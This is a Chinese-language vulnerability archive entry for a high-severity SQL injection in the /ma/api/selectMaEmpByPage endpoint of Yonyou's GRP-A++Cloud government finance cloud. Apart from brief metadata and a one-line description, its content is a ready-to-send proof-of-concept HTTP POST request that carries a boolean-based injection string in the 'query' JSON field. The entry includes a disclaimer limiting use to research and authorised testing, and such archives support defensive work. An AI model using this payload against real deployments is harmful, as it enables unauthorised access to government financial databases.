---
title: 用友政务 GRP-A++Cloud政府财务云 /ma/api/selectMaEmpByPage SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友政务GRP-A++Cloud
published: '2024-05-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0b451e2c-0777-45da-8262-d1233fff0603
biupoc_url: https://poc.biu.life/ti/Z_vjzOp-hPY3usZsgC2LKFZHl6s7Hp4-XGEc001MQaPx7ekFjdCRvrbRIdcgXrzwHWHqG_aSa8sOUGcNvgfqOD4tXuDTKNSBJ5jX8Q6tXo85NocCy9KqJmoscKmXFnmQ4V2BP2tJ-43UvA
references: []
---

# 用友政务 GRP-A++Cloud政府财务云 /ma/api/selectMaEmpByPage SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z_vjzOp-hPY3usZsgC2LKFZHl6s7Hp4-XGEc001MQaPx7ekFjdCRvrbRIdcgXrzwHWHqG_aSa8sOUGcNvgfqOD4tXuDTKNSBJ5jX8Q6tXo85NocCy9KqJmoscKmXFnmQ4V2BP2tJ-43UvA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友政务GRP-A++Cloud
- **收录日期**：2024-05-21
- **PoC 状态**：Public

## 描述

用友政务 GRP-A++Cloud政府财务云 /ma/api/selectMaEmpByPage 存在SQL注入漏洞

## PoC

```http
POST /ma/api/selectMaEmpByPage HTTP/1.1
Accept-Encoding: gzip
Connection: close
Content-Length: 112
Content-Type: application/json
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

{"rgCode":"","setYear":"2024","agencyCode":"","orgCode":"","query":"') AND 74506=745061 AND ('pzhG' LIKE 'pzhG"}
```

独立文件：[`pocs/2024/2024_用友政务-grp-a-cloud政府财务云-ma-api-selectmaempbypage-sql注入漏洞.http`](../../pocs/2024/2024_用友政务-grp-a-cloud政府财务云-ma-api-selectmaempbypage-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0b451e2c-0777-45da-8262-d1233fff0603
- 无
